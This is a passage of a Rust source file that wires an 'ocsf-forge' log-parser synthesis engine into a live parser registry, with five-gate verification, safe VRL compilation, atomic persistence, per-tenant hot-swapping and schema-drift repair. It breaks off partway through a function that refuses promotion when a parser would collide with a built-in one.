// SPDX-License-Identifier: AGPL-3.0-or-later

//! Live `ocsf-forge` Bridge for `nano-spool` (`NAN-6021`).
//!
//! Wires the standalone `ocsf-forge` crate directly into live [`ParserRegistry`] ingest:
//! - [`ForgeAutoSynthesizer`]: wraps [`ocsf_forge::ForgeEngine`] built from
//!   [`ocsf_forge::backend::AutoBackend::from_env()`] (uses Ollama/Anthropic/OpenAI/Gemini when
//!   configured, or `$0` offline [`ocsf_forge::backend::DeterministicBackend`] when offline).
//! - [`ForgeAutoSynthesizer::forge_and_hotswap_for_tenant`] & [`forge_and_hotswap_for_tenant`]:
//!   runs full 5-Gate CEGIS synthesis, REFUSES to promote broken/failing VRL, atomically persists
//!   `<auto_parsers_dir>/<parser_name>/parser.yaml` (tmp + fsync + rename), compiles under safe
//!   VRL allowlist, and performs `< 1 ms` lock-free `ArcSwap` hot-swap scoped strictly to
//!   `tenant_id` (preserving tenant quarantine and routing isolation).
//! - [`ForgeAutoSynthesizer::load_persisted_auto_parsers`]: reloads persisted
//!   `<data_dir>/auto_parsers/*/parser.yaml` on startup so forged parsers survive restarts.
//! - [`ForgeAutoSynthesizer::check_and_repair_drift`]: detects schema drift from live per-parser
//!   health counters (`base_event_fallbacks` ratio & novel `unmapped` key spikes), invokes
//!   `ForgeEngine::repair_on_drift`, and enforces the hard 100% golden-sample regression gate
//!   before hot-swapping v2 (keeping v1 live and surfacing structured diagnostics on regression).

use crate::ingest::fingerprint::{
    normalize_quarantine_source_hint, structural_fingerprint, QuarantineKey, DEFAULT_TENANT_ID,
};
use crate::ingest::registry::{
    compile_vrl_program_with_safe_fallback, resolve_default_parsers_dir, CompileFailure,
    HotSwapParserMetadata, ParserDriftSnapshot, ParserRegistry, ParserYaml,
};
use anyhow::{anyhow, bail, Context, Result};
use ocsf_forge::backend::{AutoBackend, SynthesizerBackend};
use ocsf_forge::cegis::{parse_parser_yaml, DriftRepairResult, ForgeConfig, ForgeEngine};
use ocsf_forge::contract::OcsfContract;
use ocsf_forge::ir::{ActivityRule, BranchSpec, FramingSpec, OcsfParserIr, RouterSpec};
use ocsf_forge::profiler::profile_samples;
use ocsf_forge::types::{Diagnostic, FeedProfile, ForgeArtifact, TokenUsage, VerificationReport};
use ocsf_forge::verifier::{
    clamp_min_entity_coverage, compile_vrl_safe, execute_vrl_on_sample,
    verify_parser_with_contract, DEFAULT_MIN_ENTITY_COVERAGE,
};
use ocsf_forge::vrl_compiler::compile_ir_to_vrl_with_contract;
use serde::{Deserialize, Serialize};
use serde_json::Value as JsonValue;
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, RwLock};
use std::time::{Duration, Instant};
use xxhash_rust::xxh3::xxh3_64;

/// Default cooldown (in seconds) after a blocked drift repair before re-attempting repair (P2-3).
pub const DEFAULT_BLOCKED_REPAIR_COOLDOWN_SECS: u64 = 900;

/// Default minimum interval (in seconds) between consecutive promotions for the same parser
/// (flap breaker protecting `ForgeDaemon` and live drift repair against noisy feeds).
pub const DEFAULT_MIN_PROMOTE_INTERVAL_SECS: u64 = 3_600;

fn default_blocked_repair_cooldown_secs() -> u64 {
    DEFAULT_BLOCKED_REPAIR_COOLDOWN_SECS
}

fn default_min_promote_interval_secs() -> u64 {
    DEFAULT_MIN_PROMOTE_INTERVAL_SECS
}

/// Subdirectory under `<data_dir>` where forged parsers are persisted across restarts.
pub const AUTO_PARSERS_SUBDIR: &str = "auto_parsers";
/// Subdirectory under `<auto_parsers_dir>` holding immutable versioned parser archives
/// (`<auto_parsers_dir>/.revisions/<sanitized_tenant>/<sanitized_name>/v<N>.yaml`).
pub const REVISIONS_SUBDIR: &str = ".revisions";
/// Environment override for the maximum number of archived revisions retained per parser
/// (`0` = unlimited). Defaults to [`DEFAULT_MAX_ARCHIVED_REVISIONS`].
pub const ENV_FORGE_MAX_REVISIONS: &str = "NANO_FORGE_MAX_REVISIONS";
/// Default cap on archived revisions kept under `.revisions/<tenant>/<parser>/` so a noisy or
/// repeatedly-repaired parser can never accumulate thousands of revision files on disk.
pub const DEFAULT_MAX_ARCHIVED_REVISIONS: usize = 50;
/// Subdirectory under `<auto_parsers_dir>` holding staged (not yet auto-promoted) parser drafts.
pub const STAGED_SUBDIR: &str = ".staged";
/// Marker file placed inside `<auto_parsers_dir>/<safe_tenant>/<safe_name>/` when disabled.
pub const DISABLED_MARKER_FILENAME: &str = ".disabled";
/// Canonical parser definition file written inside `<auto_parsers_dir>/<parser_name>/`.
pub const PARSER_YAML_FILENAME: &str = "parser.yaml";
/// Sidecar provenance & tenant-fingerprint metadata persisted alongside `parser.yaml`.
pub const FORGE_META_FILENAME: &str = "forge_meta.json";

/// Return `<data_dir>/auto_parsers`.
pub fn auto_parsers_dir_for_data_dir(data_dir: &Path) -> PathBuf {
    data_dir.join(AUTO_PARSERS_SUBDIR)
}

/// Sidecar provenance stored atomically next to `<auto_parsers_dir>/<parser_name>/parser.yaml`
/// so tenant-scoped fingerprint routing and drift baselines survive restarts.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ForgePersistedMeta {
    pub parser_name: String,
    pub source_type: String,
    pub ocsf_version: String,
    pub tenant_id: String,
    #[serde(default)]
    pub fingerprints: Vec<String>,
    pub backend_used: String,
    pub revision: u64,
    pub updated_at_ms: i64,
    #[serde(default)]
    pub baseline_unmapped_keys: Vec<String>,
    /// Persisted [`OcsfParserIr`] snapshot so subsequent drift repairs preserve v1 bindings.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ir: Option<OcsfParserIr>,
    /// True when this persisted parser is an authorized tenant-scoped repair/override of a
    /// built-in parser so restart reload binds it to `by_tenant_name`/`by_tenant_match` ONLY
    /// without mutating global built-ins (`NEW-P0-1`).
    #[serde(default)]
    pub is_builtin_override: bool,
    /// True when this parser was explicitly disabled; `load_persisted_auto_parsers` refuses
    /// to reactivate disabled parsers across restarts.
    #[serde(default)]
    pub disabled: bool,
}

/// In-memory record of an auto-forged parser tracked by [`ForgeAutoSynthesizer`].
#[derive(Debug, Clone)]
pub struct AutoForgedParserRecord {
    pub parser_name: String,
    pub source_type: String,
    pub ocsf_version: String,
    pub tenant_id: String,
    pub fingerprints: Vec<String>,
    pub backend_used: String,
    pub revision: u64,
    pub updated_at_ms: i64,
    pub parser_yaml: String,
    /// Precomputed SHA-256 hex digest of `parser_yaml` (empty when `parser_yaml` is empty) so
    /// `/internal/parsers/forge/status` never re-hashes or clones `parser_yaml` per request.
    pub yaml_sha256: String,
    pub ir: Option<OcsfParserIr>,
    pub persisted_path: Option<PathBuf>,
    pub disabled: bool,
    pub last_drift_blocked_reason: Option<String>,
    pub last_drift_blocked_at_ms: Option<i64>,
    pub last_drift_regression_errors: Vec<String>,
}

/// Public status summary for one auto-forged parser (returned by `/internal/parsers/forge/status`).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AutoForgedParserStatus {
    pub parser_name: String,
    pub source_type: String,
    pub ocsf_version: String,
    pub tenant_id: String,
    pub fingerprints: Vec<String>,
    pub backend_used: String,
    pub revision: u64,
    pub updated_at_ms: i64,
    pub yaml_bytes: usize,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub yaml_sha256: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub persisted_path: Option<String>,
    #[serde(default)]
    pub disabled: bool,
    /// Whether this parser is actively loaded in the live `ParserRegistry` routing table,
    /// populated live by `GET /internal/parsers/forge/status`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub loaded_in_registry: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub last_drift_blocked_reason: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub last_drift_blocked_at_ms: Option<i64>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub last_drift_regression_errors: Vec<String>,
}

impl From<&AutoForgedParserRecord> for AutoForgedParserStatus {
    fn from(r: &AutoForgedParserRecord) -> Self {
        Self {
            parser_name: r.parser_name.clone(),
            source_type: r.source_type.clone(),
            ocsf_version: r.ocsf_version.clone(),
            tenant_id: r.tenant_id.clone(),
            fingerprints: r.fingerprints.clone(),
            backend_used: r.backend_used.clone(),
            revision: r.revision,
            updated_at_ms: r.updated_at_ms,
            yaml_bytes: r.parser_yaml.len(),
            yaml_sha256: (!r.yaml_sha256.is_empty()).then(|| r.yaml_sha256.clone()),
            persisted_path: r
                .persisted_path
                .as_ref()
                .map(|p| p.display().to_string()),
            disabled: r.disabled,
            loaded_in_registry: None,
            last_drift_blocked_reason: r.last_drift_blocked_reason.clone(),
            last_drift_blocked_at_ms: r.last_drift_blocked_at_ms,
            last_drift_regression_errors: r.last_drift_regression_errors.clone(),
        }
    }
}

/// Immutable sidecar metadata persisted next to `<auto_parsers_dir>/.revisions/<tenant>/<name>/v<N>.yaml`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ParserRevisionMeta {
    pub version: u64,
    pub parser_name: String,
    pub source_type: String,
    pub ocsf_version: String,
    pub tenant_id: String,
    #[serde(default)]
    pub fingerprints: Vec<String>,
    pub backend_used: String,
    pub created_at_ms: i64,
    pub yaml_bytes: usize,
    pub yaml_hash: String,
    #[serde(default)]
    pub baseline_unmapped_keys: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ir: Option<OcsfParserIr>,
    #[serde(default)]
    pub is_builtin_override: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub rollback_from_version: Option<u64>,
}

/// Public summary of one archived immutable parser revision returned by [`list_parser_revisions`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ParserRevisionEntry {
    pub version: u64,
    pub parser_name: String,
    pub tenant_id: String,
    pub source_type: String,
    pub ocsf_version: String,
    pub backend_used: String,
    pub created_at_ms: i64,
    pub yaml_bytes: usize,
    pub yaml_hash: String,
    pub active: bool,
    pub file_path: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub rollback_from_version: Option<u64>,
}

/// Result returned by [`ForgeAutoSynthesizer::rollback_parser`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ParserRollbackResult {
    pub parser_name: String,
    pub tenant_id: String,
    pub rolled_back_to_version: u64,
    pub new_revision: u64,
    pub generation: u64,
    pub hotswap_us: u64,
    pub persisted_path: String,
}

/// Result returned by [`ForgeAutoSynthesizer::set_parser_disabled`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ParserToggleResult {
    pub parser_name: String,
    pub tenant_id: String,
    pub disabled: bool,
    pub generation: u64,
    pub hotswap_us: u64,
}

/// Result returned by [`ForgeAutoSynthesizer::delete_parser`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ParserDeleteResult {
    pub parser_name: String,
    pub tenant_id: String,
    pub removed_from_registry: bool,
    pub removed_from_disk: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub generation: Option<u64>,
    pub hotswap_us: u64,
}

/// Structured outcome of [`ForgeAutoSynthesizer::forge_and_hotswap_for_tenant`].
///
/// If any of the 5 verification gates fail, `promoted` is `false`, `generation` is `None`,
/// `persisted_path` is `None`, and the live [`ParserRegistry`] is NEVER modified.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ForgeHotSwapResult {
    pub promoted: bool,
    pub parser_name: String,
    pub source_type: String,
    pub ocsf_version: String,
    pub tenant_id: String,
    pub fingerprint: String,
    pub backend_used: String,
    pub rounds_used: usize,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub generation: Option<u64>,
    pub hotswap_us: u64,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub persisted_path: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub rejection_reason: Option<String>,
    pub diagnostics: Vec<Diagnostic>,
    pub verification: VerificationReport,
    pub parser_vrl: String,
    pub parser_yaml: String,
}

/// Summary returned by [`ForgeAutoSynthesizer::load_persisted_auto_parsers`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AutoParsersLoadReport {
    pub dir: String,
    pub total_found: usize,
    pub loaded_ok: usize,
    #[serde(default)]
    pub disabled_skipped: usize,
    pub loaded_parsers: Vec<String>,
    pub failures: Vec<CompileFailure>,
}

/// Threshold policy controlling when live schema-drift triggers `repair_on_drift`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DriftPolicy {
    /// Minimum total parsed events before drift ratios are evaluated.
    pub min_events: u64,
    /// Trigger drift when `base_event_fallbacks / total_events` exceeds this ratio.
    pub max_fallback_ratio: f64,
    /// Trigger drift when `unmapped_key_spike_events / total_events` exceeds this ratio.
    pub max_unmapped_spike_ratio: f64,
    /// Minimum distinct novel unmapped keys required to classify an unmapped key spike.
    pub min_novel_unmapped_keys: usize,
    /// Minimum raw drifted samples captured in the ring buffer before invoking repair.
    pub min_drift_samples: usize,
    /// Cooldown window (seconds) after a blocked drift repair before re-attempting (`0` = disabled).
    #[serde(default = "default_blocked_repair_cooldown_secs")]
    pub blocked_repair_cooldown_secs: u64,
    /// Per-parser minimum interval (seconds) between consecutive drift-repair promotions
    /// (flap breaker; default `3600`, `0` = disabled).
    #[serde(default = "default_min_promote_interval_secs")]
    pub min_promote_interval_secs: u64,
}

impl Default for DriftPolicy {
    fn default() -> Self {
        Self {
            min_events: 100,
            max_fallback_ratio: 0.15,
            max_unmapped_spike_ratio: 0.25,
            min_novel_unmapped_keys: 1,
            min_drift_samples: 5,
            blocked_repair_cooldown_secs: DEFAULT_BLOCKED_REPAIR_COOLDOWN_SECS,
            min_promote_interval_secs: DEFAULT_MIN_PROMOTE_INTERVAL_SECS,
        }
    }
}

/// Specific condition that triggered live schema-drift detection.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum DriftTriggerReason {
    None,
    BaseEventFallbackSpike {
        fallback_ratio: f64,
        threshold: f64,
        fallbacks: u64,
        total_events: u64,
    },
    UnmappedKeySpike {
        unmapped_spike_ratio: f64,
        threshold: f64,
        spike_events: u64,
        total_events: u64,
        novel_keys: Vec<String>,
    },
    Combined {
        fallback_ratio: f64,
        unmapped_spike_ratio: f64,
        novel_keys: Vec<String>,
    },
}

impl DriftTriggerReason {
    pub fn is_triggered(&self) -> bool {
        !matches!(self, Self::None)
    }
}

fn default_retention_ratio() -> f64 {
    1.0
}

/// Resolved source YAML & optional prior IR for an auto-forged OR built-in parser undergoing repair.
#[derive(Debug, Clone)]
pub struct ResolvedParserSource {
    pub parser_yaml: String,
    pub tenant_id: String,
    pub fingerprints: Vec<String>,
    pub prior_ir: Option<OcsfParserIr>,
    pub is_builtin: bool,
}

/// Structured outcome of [`ForgeAutoSynthesizer::check_and_repair_drift`] and
/// [`ForgeAutoSynthesizer::repair_parser_yaml`].
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DriftCheckOutcome {
    pub parser_name: String,
    pub drift_detected: bool,
    pub trigger_reason: DriftTriggerReason,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub telemetry: Option<ParserDriftSnapshot>,
    pub repair_attempted: bool,
    pub promotion_allowed: bool,
    pub promoted_v2: bool,
    pub v1_kept_live: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub generation: Option<u64>,
    pub hotswap_us: u64,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub persisted_path: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub blocked_reason: Option<String>,
    pub golden_total: usize,
    pub golden_passed: usize,
    pub regression_errors: Vec<String>,
    #[serde(default = "default_retention_ratio")]
    pub v1_field_retention_ratio: f64,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub dropped_v1_fields: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub backend_used: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub verification: Option<VerificationReport>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub repaired_yaml: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub token_usage: Option<TokenUsage>,
}

/// Structured 5-Gate + golden-sample validation result for an arbitrary `parser.yaml`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ValidateParserYamlReport {
    pub parser_name: String,
    pub ocsf_version: String,
    pub passed: bool,
    pub golden_total: usize,
    pub golden_passed: usize,
    pub golden_failures: Vec<String>,
    /// Maximum sanitized embedded golden samples retained for cold replay on promotion
    /// (`max(12, min(ir_branch_count, 64))`).
    #[serde(default)]
    pub embedded_golden_cap: usize,
    /// Optional advisory warnings (for example when input samples exceed `embedded_golden_cap`).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub warnings: Vec<String>,
    pub verification: VerificationReport,
}

/// Cached metadata derived from the last loaded/promoted `parser.yaml` so idempotent revisioned
/// promotes can short-circuit before YAML/VRL compilation, verification, and disk writes.
#[derive(Debug, Clone)]
struct TrackedPromoteCache {
    yaml_sha256: String,
    yaml_default_source_type: String,
    yaml_embedded_fingerprints: Vec<String>,
    last_samples_sha256: Option<String>,
}

/// Snapshot returned when `POST /internal/parsers/forge/promote` matches the parser already
/// loaded in memory with zero VRL compilation, verification, or disk writes.
#[derive(Debug, Clone)]
pub(crate) struct UnchangedPromoteMatch {
    pub parser_name: String,
    pub source_type: String,
    pub ocsf_version: String,
    pub tenant_id: String,
    pub fingerprint: String,
    pub backend_used: String,
    pub generation: u64,
    pub persisted_path: Option<String>,
    pub yaml_sha256: String,
    pub installed_disabled: bool,
}

/// Persisted filename for blocked-repair cooldown & exponential backoff state (covers both
/// built-in and tracked auto-forged parsers across restarts).
const DRIFT_BLOCKED_FILENAME: &str = ".drift_blocked.json";
const MAX_DRIFT_BLOCKED_ENTRIES: usize = 2048;
const MAX_DRIFT_BLOCKED_BACKOFF_SECS: u64 = 86_400;
const MAX_DAEMON_TRACKED_ENTRIES: usize = 4096;

/// Persisted per-`(tenant_id, parser_name)` blocked-repair exponential backoff state.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DriftBlockedState {
    pub consecutive_failures: u32,
    pub last_blocked_at_ms: i64,
    pub next_retry_after_ms: i64,
    pub reason: String,
    #[serde(default)]
    pub regression_errors: Vec<String>,
}

/// Live `ocsf-forge` synthesis, persistence, reload, and drift-repair bridge.
pub struct ForgeAutoSynthesizer {
    engine: Arc<ForgeEngine>,
    /// Keyed strictly by `(tenant_id, parser_name_lc)` so tenants never collide (P0-4).
    tracked: RwLock<BTreeMap<(String, String), AutoForgedParserRecord>>,
    /// Sidecar promote-equivalence metadata keyed identically to `tracked`.
    promote_cache: RwLock<BTreeMap<(String, String), TrackedPromoteCache>>,
    /// Dedicated blocked-repair backoff map keyed by `(tenant_id, parser_name_lc)` so built-in
    /// parsers (which are not in `tracked`) also receive exponential backoff across restarts.
    drift_blocked: RwLock<BTreeMap<(String, String), DriftBlockedState>>,
    /// Serializes immutable disk revision archive writes so concurrent promotions never race on `v<N>`.
    revision_lock: Mutex<()>,
    drift_policy: DriftPolicy,
    /// Built-in parsers directory (defaults to [`DEFAULT_PARSERS_DIR`]) searched when resolving
    /// existing `parser.yaml` sources for schema-drift repair of built-in parsers.
    builtin_parsers_dir: PathBuf,
}

impl ForgeAutoSynthesizer {
    /// Construct a live bridge backed by [`AutoBackend::from_env()`] (automatically picks
    /// Ollama / OpenAI / Anthropic / Gemini when configured, or `$0` offline deterministic
    /// synthesis when offline).
    pub fn from_env() -> Self {
        Self::from_env_with_config(ForgeConfig::default())
    }

    /// Construct an env-driven bridge with explicit [`ForgeConfig`].
    pub fn from_env_with_config(config: ForgeConfig) -> Self {
        let backend = AutoBackend::from_env().into_arc();
        Self::with_engine(ForgeEngine::with_backend(config, backend))
    }

    /// Construct a `$0` completely offline deterministic bridge.
    pub fn offline() -> Self {
        Self::with_engine(ForgeEngine::offline(ForgeConfig::default()))
    }

    /// Construct a bridge around a custom [`ForgeEngine`] (e.g. custom backend or schema contract).
    pub fn with_engine(engine: ForgeEngine) -> Self {
        // A unit test binary cannot serve as the VRL worker.
        #[cfg(test)]
        ocsf_forge::vrl_sandbox::permit_in_process_for_test_harness();
        Self {
            engine: Arc::new(engine),
            tracked: RwLock::new(BTreeMap::new()),
            promote_cache: RwLock::new(BTreeMap::new()),
            drift_blocked: RwLock::new(BTreeMap::new()),
            revision_lock: Mutex::new(()),
            drift_policy: DriftPolicy::default(),
            builtin_parsers_dir: resolve_default_parsers_dir(),
        }
    }

    /// Construct a bridge with a specific [`SynthesizerBackend`] and [`ForgeConfig`].
    pub fn with_backend(config: ForgeConfig, backend: Arc<dyn SynthesizerBackend>) -> Self {
        Self::with_engine(ForgeEngine::with_backend(config, backend))
    }

    /// Override the [`DriftPolicy`] thresholds used by [`Self::evaluate_drift`] and
    /// [`Self::check_and_repair_drift`].
    pub fn with_drift_policy(mut self, policy: DriftPolicy) -> Self {
        self.drift_policy = policy;
        self
    }

    /// Configure the built-in parsers directory searched by [`Self::resolve_existing_parser_source`]
    /// when repairing schema drift on built-in parsers (defaults to [`DEFAULT_PARSERS_DIR`]).
    pub fn with_builtin_parsers_dir(mut self, dir: impl Into<PathBuf>) -> Self {
        self.builtin_parsers_dir = dir.into();
        self
    }

    pub fn builtin_parsers_dir(&self) -> &Path {
        &self.builtin_parsers_dir
    }

    pub fn backend_name(&self) -> &str {
        self.engine.backend_name()
    }

    pub fn ocsf_version(&self) -> &str {
        self.engine.active_contract().version()
    }

    pub fn engine(&self) -> &ForgeEngine {
        self.engine.as_ref()
    }

    pub fn drift_policy(&self) -> &DriftPolicy {
        &self.drift_policy
    }

    /// Run Stage-1 profiling via `ocsf_forge::profiler::profile_samples`.
    pub fn profile(&self, samples: &[String]) -> FeedProfile {
        profile_samples(samples)
    }

    /// Run 5-Gate CEGIS synthesis WITHOUT hot-swapping or persisting.
    pub async fn forge_only(
        &self,
        samples: &[String],
        source_hint: Option<&str>,
    ) -> Result<ForgeArtifact> {
        if samples.is_empty() {
            bail!("at least one non-empty raw log sample is required for ocsf-forge synthesis");
        }
        self.engine.forge(samples, source_hint).await
    }

    /// Synthesize, 5-Gate verify, atomically persist (when `auto_parsers_dir` is `Some`),
    /// compile, and `< 1 ms` `ArcSwap` hot-swap + promote `fingerprint` for `tenant_id` ONLY!
    ///
    /// Hard safety invariant: if `!artifact.verification.passed`, this method REFUSES to
    /// persist or hot-swap, returning `ForgeHotSwapResult { promoted: false, ... }` with full
    /// structured diagnostics while leaving `registry` completely untouched.
    pub async fn forge_and_hotswap_for_tenant(
        &self,
        registry: &ParserRegistry,
        tenant_id: &str,
        fingerprint: &str,
        samples: &[String],
        auto_parsers_dir: Option<&Path>,
    ) -> Result<ForgeHotSwapResult> {
        self.forge_and_hotswap_for_tenant_with_hint(
            registry,
            tenant_id,
            fingerprint,
            None,
            samples,
            auto_parsers_dir,
        )
        .await
    }

    /// Same as [`Self::forge_and_hotswap_for_tenant`] with an optional `source_hint`.
    pub async fn forge_and_hotswap_for_tenant_with_hint(
        &self,
        registry: &ParserRegistry,
        tenant_id: &str,
        fingerprint: &str,
        source_hint: Option<&str>,
        samples: &[String],
        auto_parsers_dir: Option<&Path>,
    ) -> Result<ForgeHotSwapResult> {
        let non_empty: Vec<String> = samples
            .iter()
            .map(|s| s.trim())
            .filter(|s| !s.is_empty())
            .map(ToOwned::to_owned)
            .collect();
        if non_empty.is_empty() {
            bail!("at least one non-empty raw log sample is required for forge_and_hotswap");
        }

        let effective_tenant = normalize_tenant_id(tenant_id);
        let effective_fp = if fingerprint.trim().is_empty() {
            structural_fingerprint(&non_empty[0])
        } else {
            fingerprint.trim().to_string()
        };

        let artifact = self.engine.forge(&non_empty, source_hint).await?;
        self.promote_verified_artifact(
            registry,
            artifact,
            &effective_tenant,
            &effective_fp,
            &non_empty,
            auto_parsers_dir,
        )
    }

    /// Enforce the 5-Gate check on an already-forged [`ForgeArtifact`], persist atomically,
    /// compile safely, and hot-swap scoped strictly to `tenant_id`.
    pub fn promote_verified_artifact(
        &self,
        registry: &ParserRegistry,
        mut artifact: ForgeArtifact,
        tenant_id: &str,
        fingerprint: &str,
        samples: &[String],
        auto_parsers_dir: Option<&Path>,
    ) -> Result<ForgeHotSwapResult> {
        let effective_tenant = normalize_tenant_id(tenant_id);
        let effective_fp = if fingerprint.trim().is_empty() {
            samples
                .first()
                .map(|s| structural_fingerprint(s))
                .unwrap_or_else(|| "auto:unknown".to_string())
        } else {
            fingerprint.trim().to_string()
        };

        // HARD 5-GATE SAFETY BARRIER (B15): NEVER blindly trust `artifact.verification.passed`!
        // Always re-verify static IR, deterministic IR->VRL equivalence, and full Gates 1-5
        // against real samples before persisting or hot-swapping.
        let verify_samples: Vec<String> = {
            let from_arg: Vec<String> = samples
                .iter()
                .map(|s| s.trim())
                .filter(|s| !s.is_empty())
                .map(ToOwned::to_owned)
                .collect();
            if !from_arg.is_empty() {
                from_arg
            } else {
                artifact
                    .ir
                    .golden_samples
                    .iter()
                    .map(|g| g.raw.trim())
                    .filter(|s| !s.is_empty())
                    .map(ToOwned::to_owned)
                    .collect()
            }
        };

        let contract = self.engine.active_contract();
        let mut effective_verification = if verify_samples.is_empty() {
            let mut rep = VerificationReport::default();
            rep.errors.push(Diagnostic {
                gate: "gate2_runtime".to_string(),
                code: "NO_VERIFICATION_SAMPLES".to_string(),
                attribute_path: "$samples".to_string(),
                message: "Refused promotion: no verification samples or golden samples available to re-verify Gates 1-5".to_string(),
                suggestion: Some("Provide non-empty samples or embedded golden samples before promoting.".to_string()),
            });
            rep
        } else {
            let profile = profile_samples(&verify_samples);
            verify_parser_with_contract(
                &profile,
                &artifact.ir,
                &artifact.parser_vrl,
                &verify_samples,
                DEFAULT_MIN_ENTITY_COVERAGE,
                contract,
            )
        };

        for hit in ocsf_forge::identity_guard::constant_identities(&artifact.ir) {
            effective_verification.gate1_compile_ok = false;
            effective_verification.passed = false;
            effective_verification.errors.push(hit.diagnostic());
        }
        if let Err(static_errs) = artifact.ir.validate_static() {
            effective_verification.gate1_compile_ok = false;
            effective_verification.passed = false;
            effective_verification.errors.push(Diagnostic {
                gate: "gate1_compile".to_string(),
                code: "IR_STATIC_INVALID".to_string(),
                attribute_path: "$ir".to_string(),
                message: format!("Artifact IR failed static validation: {}", static_errs.join("; ")),
                suggestion: None,
            });
        } else {
            match compile_ir_to_vrl_with_contract(&artifact.ir, contract) {
                Ok(expected_vrl) => {
                    if !vrl_sources_match(&expected_vrl, &artifact.parser_vrl) {
                        effective_verification.gate1_compile_ok = false;
                        effective_verification.passed = false;
                        effective_verification.errors.push(Diagnostic {
                            gate: "gate1_compile".to_string(),
                            code: "IR_VRL_MISMATCH".to_string(),
                            attribute_path: "$vrl".to_string(),
                            message: "Artifact parser_vrl does not match deterministically compiled IR".to_string(),
                            suggestion: Some("Recompile parser_vrl directly from declarative IR before promoting.".to_string()),
                        });
                    }
                }
                Err(err) => {
                    effective_verification.gate1_compile_ok = false;
                    effective_verification.passed = false;
                    effective_verification.errors.push(Diagnostic {
                        gate: "gate1_compile".to_string(),
                        code: "IR_COMPILE_ERROR".to_string(),
                        attribute_path: "$ir".to_string(),
                        message: format!("Failed to deterministically compile artifact IR: {err}"),
                        suggestion: None,
                    });
                }
            }
        }

        if !artifact.verification.passed || !effective_verification.passed {
            let verif_to_report = if !effective_verification.passed {
                effective_verification
            } else {
                artifact.verification
            };
            let reason = format_verification_rejection(&verif_to_report);
            tracing::warn!(
                parser = %artifact.parser_name,
                tenant = %effective_tenant,
                reason = %reason,
                "ocsf-forge refused promotion: 5-Gate re-verification failed"
            );
            return Ok(ForgeHotSwapResult {
                promoted: false,
                parser_name: artifact.parser_name,
                source_type: artifact.source_type,
                ocsf_version: artifact.ocsf_version,
                tenant_id: effective_tenant,
                fingerprint: effective_fp,
                backend_used: artifact.backend_used,
                rounds_used: artifact.rounds_used,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                rejection_reason: Some(reason),
                diagnostics: verif_to_report.errors.clone(),
                verification: verif_to_report,
                parser_vrl: artifact.parser_vrl,
                parser_yaml: artifact.parser_yaml,
            });
        }
        artifact.verification = effective_verification;

        // Compile under strict safe VRL 0.38 allowlist before persisting or swapping!
        let compiled = match compile_vrl_safe(&artifact.parser_vrl) {
            Ok(c) => c,
            Err(compile_err) => {
                let reason = format!("safe VRL 0.38 compile failed prior to hot-swap: {compile_err}");
                return Ok(ForgeHotSwapResult {
                    promoted: false,
                    parser_name: artifact.parser_name,
                    source_type: artifact.source_type,
                    ocsf_version: artifact.ocsf_version,
                    tenant_id: effective_tenant,
                    fingerprint: effective_fp,
                    backend_used: artifact.backend_used,
                    rounds_used: artifact.rounds_used,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    rejection_reason: Some(reason),
                    diagnostics: artifact.verification.errors.clone(),
                    verification: artifact.verification,
                    parser_vrl: artifact.parser_vrl,
                    parser_yaml: artifact.parser_yaml,
                });
            }
        };

        let safe_name = sanitize_parser_name(&artifact.parser_name)?;
        let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
        let mut match_values = vec![artifact.source_type.clone()];
        if let Some(stripped) = safe_name.strip_suffix("_ocsf") {
            if !match_values.iter().any(|m| m == stripped) {
                match_values.push(stripped.to_string());
            }
        }

        // P0-4: Forbid auto-forged parsers from overwriting or shadowing built-in parsers!
        if let Some(collision) =
            registry.would_auto_forged_collide_with_builtin(&safe_name, &match_values)
        {
            tracing::warn!(
                parser = %safe_name,
                tenant = %effective_tenant,
                reason = %collision,
                "ocsf-forge refused promotion: built-in parser collision"
            );
            return Ok(ForgeHotSwapResult {
                promoted: false,
                parser_name: safe_name,
                source_type: artifact.source_type,
                ocsf_version: artifact.ocsf_version,
